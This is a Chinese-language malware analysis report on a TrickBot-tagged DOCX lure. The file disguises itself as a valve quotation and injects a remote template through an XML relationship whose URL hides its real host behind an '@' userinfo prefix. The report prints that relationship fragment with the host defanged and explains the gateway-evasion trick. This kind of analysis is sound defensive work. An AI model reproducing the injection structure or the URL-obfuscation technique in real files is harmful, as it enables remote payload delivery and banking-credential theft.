# [sample] TrickBot 零宏远程模板注入与 HTTP Userinfo 域名混淆样本（settings.xml.rels · 借助超长 9090... + @ 绕过正则提取指向 lkbx[.]in · 1a71a8bc）

* **攻击类型**：其他用户行为诱骗（OOXML 零宏远程模板注入 + RFC-3986 HTTP Userinfo `@` 域名解析混淆 + 嵌入外贸报价单页脚掩护 / Zero-Macro Remote Template Injection + URL Authority Confusion） · 表面不含任何 VBA 宏代码，却在 `word/_rels/settings.xml.rels` 中写入带超长数字前缀与 `@` 认证分隔符的外部模板链接，诱骗常规正则安全网关误判主机名；Word 打开时按标准解析 `@` 后的真实域名 `lkbx[.]in/TZAs32` 自动请求远端恶意模板
* **活跃时间与地区**：2025-11-05 首次捕获（MalwareBazaar 归档；文档内置 `core.xml` 创建/修改时间戳 `2025-10-23T11:58:00Z`–`11:59:00Z`） · 面向外贸/制造业及企业 Windows 办公终端（内嵌阀门报价表涉及中国浙江温州企业与巴西客户英文商业往来文本）；实际波及范围与涉案金额未在公开样本档案中披露
* **涉事软件与样本**：
  * **诱饵文档载体**：`1a71a8bc099c9ab4d4c65431aa2190690ee0be76536c430e1acaf79254b4a455.docx`（归档落盘扩展名 `.doc`，`329,191` 字节 OOXML ZIP 容器，魔数 `504B0304`，含 `23` 个容器条目；`docProps/core.xml` 作者 `91974`、`app.xml` 公司字段 `Grizli777`）
  * **掩护内嵌对象（本地 OOXML 解包实测）**：`word/footer2.xml` 嵌入 OLE 工作表 `word/embeddings/Microsoft_Office_Excel_Worksheet1.xlsx`（`168,625` 字节，内含 `JIANGNAN VALVE CO.,LTD` 面向 `RTS Válvulas` 的工业阀门报价表及内嵌 PDF OLE 对象）与渲染图 `word/media/image1.emf`（`3,128,832` 字节）
  * **远程模板混淆外链（已去活）**：`hxxps://.............90909090909009090909090090909009009090900090090099090090909?&@lkbx[.]in/TZAs32?&bandolier`（位于 `word/_rels/settings.xml.rels`，真实远端模板载荷未落盘于本地容器内）
  * **恶意家族与归属标签**：`TrickBot-UserinfoAtSign-DOCX`（原档案与 MalwareBazaar 标签为 `TrickBot`；注：文档本体不含二阶段银行木马载荷，家族归因源自归档情报标签）
  * **SHA-256**：`1a71a8bc099c9ab4d4c65431aa2190690ee0be76536c430e1acaf79254b4a455`
  * **本地样本总库**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/TrickBot-UserinfoAtSign-DOCX_1a71a8bc099c_1a71a8bc099c9ab4d4c65431aa2190690ee0be76536c430e1acaf79254b4a455.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/TrickBot-UserinfoAtSign-DOCX_1a71a8bc099c9ab4.doc`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：以零宏 `.docx` 混入正常外贸报价单并绕过邮件宏管控

* **行为序列与强迫交互**：
  1. 攻击者将伪造为商贸文档的 OOXML 文件（`329,191` 字节，虽以 `.doc` 后缀存放但内部为标准 ZIP/OOXML 包）作为邮件附件投递，文档容器内完全不包含 `vbaProject.bin` 等本地宏工程。
  2. 为增强打开后的真实感，文档正文中保留空白段落并借 `word/footer2.xml` 挂载一份内嵌 Excel 报价表 `Microsoft_Office_Excel_Worksheet1.xlsx` 与大图元文件 `image1.emf`，模拟正常工业阀门外贸报价单样式。
* **真实诱骗原话 / 界面文案**：

> **【内嵌商业报价表正文信息（静态提取自 `Microsoft_Office_Excel_Worksheet1.xlsx`）】**
> * `"JIANGNAN VALVE CO.,LTD / QUOTATION / Attn: Marcelo Saviolli / Sender: Chris / To: RTS Válvulas"`（英语，工业阀门商业报价单表头：“江南阀门有限公司 / 报价单 / 收件人：Marcelo Saviolli / 发件人：Chris / 致：RTS Válvulas”）

#### 阶段 2：借 RFC-3986 Userinfo `@` 语法隐藏真实远端主机名穿透 URL 正则审计

* **行为序列与强迫交互**：
  1. 文档在 `word/settings.xml` 中声明外部附加模板 `<w:attachedTemplate r:id="rId1"/>`，并在 `word/_rels/settings.xml.rels` 中将 `Target` 构造为以大量 `.` 与 `90` 数字串开头、后接 `?&@lkbx[.]in/TZAs32?&bandolier` 的超长畸形 URI。
  2. 传统仅依据 `https://` 后首段字符匹配域名的邮件网关或静态规则会误将 `.............909090...` 当作非法主机名丢弃告警；而支持 RFC-3986 标准的客户端网络栈会把 `@` 之前全部解析为废弃或无效的 HTTP Userinfo 凭据字段，直连 `@` 之后的真实主机 `lkbx[.]in`。
* **真实诱骗原话 / 界面文案**：原文未披露诱导启用外部内容或邮件正文话术。

#### 阶段 3：Word 打开即静默发起远程模板拉取并加载二阶段恶意模板

* **行为序列与强迫交互**：
  1. 当受害者用 Microsoft Word 打开文档时，Word 依据 `settings.xml` 中的 `attachedTemplate` 关系自动尝试从 `hxxps://...@lkbx[.]in/TZAs32?&bandolier` 拉取远端模板文件。
  2. 依据原档案记录，远端服务器返回携带恶意宏（`.dotm`）的模板并在宿主 Word 会话内执行，进一步释放 `TrickBot` 银行木马窃取网银及企业域凭据（注：二阶段 `.dotm` 与载荷位于外网已去活端点，未封装于本地 `.doc` 包内）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **OOXML 容器与元数据特征（实样 `1a71a8bc...doc`，329,191 字节）**：
  * **扩展名错配**：外部命名为 `.doc`，但文件头魔数为 `504B0304`（OOXML ZIP 归档，共 `23` 个成员），无本地 VBA 宏流。
  * **构建元数据**：`docProps/app.xml` 含特征公司名 `Grizli777`（`AppVersion 12.0000`）；内嵌 `Microsoft_Office_Excel_Worksheet1.xlsx` 含 WPS 构建属性 `KSOProductBuildVer = 2052-12.1.0.20305` 与早年模板时间戳 `2011-09-28`。
* **关键 XML 远程模板注入片段（提取自 `word/settings.xml` 与 `word/_rels/settings.xml.rels`，URL 已去活）**：

```xml
<!-- word/settings.xml -->
<w:attachedTemplate r:id="rId1"/>

<!-- word/_rels/settings.xml.rels -->
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1"
    Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"
    Target="hxxps://.............90909090909009090909090090909009009090900090090099090090909?&amp;@lkbx[.]in/TZAs32?&amp;bandolier"
    TargetMode="External"/>
</Relationships>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原有样本档案及本地实样 `TrickBot-UserinfoAtSign-DOCX_1a71a8bc099c9ab4.doc` 静态解包整理）
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/1a71a8bc099c9ab4d4c65431aa2190690ee0be76536c430e1acaf79254b4a455/](https://bazaar.abuse.ch/sample/1a71a8bc099c9ab4d4c65431aa2190690ee0be76536c430e1acaf79254b4a455/)（来源池：`live_malwarebazaar`；原档案记录原始文件名 `1a71a8bc099c9ab4d4c65431aa2190690ee0be76536c430e1acaf79254b4a455.docx`）
  * **SHA-256**：`1a71a8bc099c9ab4d4c65431aa2190690ee0be76536c430e1acaf79254b4a455`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/TrickBot-UserinfoAtSign-DOCX_1a71a8bc099c_1a71a8bc099c9ab4d4c65431aa2190690ee0be76536c430e1acaf79254b4a455.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/TrickBot-UserinfoAtSign-DOCX_1a71a8bc099c9ab4.doc`
  * **关联本地历史归档路径**：[1a71a8bc099c9ab4d4c65431aa2190690ee0be76536c430e1acaf79254b4a455.doc](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/1a71a8bc099c9ab4/1a71a8bc099c9ab4d4c65431aa2190690ee0be76536c430e1acaf79254b4a455.doc)；[1a71a8bc099c9ab4d4c65431aa2190690ee0be76536c430e1acaf79254b4a455.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/1a71a8bc099c9ab4d4c65431aa2190690ee0be76536c430e1acaf79254b4a455.zip)
